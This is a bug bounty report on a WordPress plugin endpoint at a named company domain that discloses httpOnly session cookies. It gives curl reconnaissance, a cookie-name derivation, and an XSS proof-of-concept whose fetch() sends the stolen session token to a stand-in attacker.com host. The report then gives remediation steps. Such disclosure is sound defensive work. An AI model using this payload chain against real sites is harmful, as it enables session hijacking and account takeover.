# Report 82: WordPress `vueforms` Plugin — Unauthenticated httpOnly Cookie Disclosure via `get_cookie` REST Endpoint

**Date:** 2026-12-10  
**Severity:** Low (standalone) / Medium (as XSS amplifier)  
**Status:** New  
**Affects:** `www.northwestregisteredagent.com`  
**Program:** Corporate Tools / NWRA — HackerOne (handle: `peytonnafziger`)

---

## Summary

The custom WordPress plugin `vueforms` (developed internally by Northwest Registered Agent) exposes a REST API endpoint at `/wp-json/vueforms/v1/get_cookie` that reads server-side cookies from the browser's HTTP request and returns their values as JSON. Because this endpoint uses PHP's `$_COOKIE` superglobal (which receives **all** cookies — including `httpOnly` ones sent by the browser), any JavaScript executing on the domain can:

1. Send a `fetch()` to this endpoint (same-origin, so cookies are automatically included)
2. Retrieve the value of `httpOnly` cookies — cookies that the browser normally hides from JavaScript

The specific target is the WordPress session cookie `wordpress_logged_in_5c5d1e4f15029d16a2fc7a7199058a80`, which is set `httpOnly` and would normally be inaccessible to JavaScript even under XSS. This endpoint bypasses that protection.

**Standalone severity is Low** because unauthenticated external callers receive `{"exists":false,"cookieValue":null}` (no cookies are sent in curl requests). The vulnerability requires a XSS on `www.northwestregisteredagent.com` to be exploitable. If such an XSS exists or is later found, this endpoint **elevates it from session hijacking of non-httpOnly cookies to full session hijacking including httpOnly admin cookies**.

---

## Endpoint Details

```
GET /wp-json/vueforms/v1/get_cookie?names=COOKIE_NAME
```

- **Authentication required:** None
- **Input:** `names` query parameter — the name of a cookie to look up
- **Output:** JSON object with `exists` boolean and `cookieValue` (the cookie value if present in the request)

### Response format

```json
{
  "COOKIE_NAME": {
    "exists": true,
    "cookieName": "COOKIE_NAME",
    "cookieValue": "THE_ACTUAL_VALUE"
  }
}
```

If the cookie is not present in the request (e.g., the caller is not logged in):

```json
{
  "wordpress_logged_in_5c5d1e4f15029d16a2fc7a7199058a80": {
    "exists": false,
    "cookieName": "wordpress_logged_in_5c5d1e4f15029d16a2fc7a7199058a80",
    "cookieValue": null
  }
}
```

---

## Proof of Concept

### 1. Confirm the endpoint exists and returns correct format

```bash
curl -s --cacert /root/.ccr/ca-bundle.crt \
  -H "X-HackerOne-Handle: peytonnafziger" \
  "https://www.northwestregisteredagent.com/wp-json/vueforms/v1/get_cookie?names=wordpress_logged_in_5c5d1e4f15029d16a2fc7a7199058a80"
```

**Response:**
```json
{
  "wordpress_logged_in_5c5d1e4f15029d16a2fc7a7199058a80": {
    "exists": false,
    "cookieName": "wordpress_logged_in_5c5d1e4f15029d16a2fc7a7199058a80",
    "cookieValue": null
  }
}
```

### 2. WordPress cookie name derivation

WordPress names its session cookies using `md5(site_url)`:

```python
import hashlib
url = "https://www.northwestregisteredagent.com"
h = hashlib.md5(url.encode()).hexdigest()
# h = "5c5d1e4f15029d16a2fc7a7199058a80"
# Cookie: wordpress_logged_in_5c5d1e4f15029d16a2fc7a7199058a80
# SecCookie: wordpress_sec_5c5d1e4f15029d16a2fc7a7199058a80
```

Both `wordpress_logged_in_*` and `wordpress_sec_*` are set `httpOnly` by WordPress.

### 3. XSS-combined exploit (conceptual, requires a separate XSS)

```javascript
// Payload that runs in the context of www.northwestregisteredagent.com
fetch('/wp-json/vueforms/v1/get_cookie?names=wordpress_logged_in_5c5d1e4f15029d16a2fc7a7199058a80', {
  credentials: 'include'   // cookies automatically included, same-origin
})
.then(r => r.json())
.then(data => {
  const cookie = data['wordpress_logged_in_5c5d1e4f15029d16a2fc7a7199058a80'];
  if (cookie.exists) {
    // Exfiltrate httpOnly WordPress session token
    fetch('https://attacker.com/steal?token=' + encodeURIComponent(cookie.cookieValue));
  }
});
```

### 4. Why this matters

Without this endpoint, an XSS on `www.northwestregisteredagent.com` can only steal non-httpOnly cookies (those accessible via `document.cookie`). WordPress sets its primary session tokens `httpOnly` specifically to prevent this. The `get_cookie` endpoint removes that protection entirely for any XSS on this domain.

---

## Cookies Targeted

| Cookie name | httpOnly | Sensitivity |
|---|---|---|
| `wordpress_logged_in_5c5d1e4f15029d16a2fc7a7199058a80` | Yes | WordPress frontend session — identifies logged-in user |
| `wordpress_sec_5c5d1e4f15029d16a2fc7a7199058a80` | Yes | Secure-login variant (admin SSL enforcement) |
| `PHPSESSID` (if set) | Typically Yes | PHP session |
| Any other httpOnly cookie | Yes | Varies |

---

## Root Cause

The `vueforms` plugin exposes a REST route that calls PHP's `$_COOKIE` superglobal. `$_COOKIE` is populated server-side from the HTTP request's `Cookie` header, which includes ALL cookies the browser sends — including those with the `httpOnly` attribute. The `httpOnly` attribute only prevents `document.cookie` access from JavaScript; it has no effect on server-side PHP code that reads the cookie value from the HTTP request directly.

This turns any JavaScript execution on the domain into an equivalent of `document.cookie` access — bypassing the `httpOnly` protection.

---

## Remediation

1. **Remove the `get_cookie` REST endpoint from the `vueforms` plugin**, or restrict it to authenticated admin users only.
2. If cookie lookup is needed for legitimate purposes, restrict which cookie names can be queried (explicitly exclude session cookies such as `wordpress_logged_in_*`, `wordpress_sec_*`, `PHPSESSID`).
3. As defense in depth, verify that all WordPress session cookies are set with `SameSite=Strict` or `SameSite=Lax` to limit CSRF-style abuse.

---

## CVSS 3.1

**Standalone (no XSS):**  
`CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:U/C:L/I:N/A:N` → **3.1 (Low)**

**With XSS (combined):**  
`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:N` → **9.3 (Critical)** (the XSS is the primary vulnerability; this endpoint is an amplifier that makes it account-takeover)

Recommended filing severity: **Medium** (the endpoint is an independent, testable weakness regardless of whether a current XSS exists).
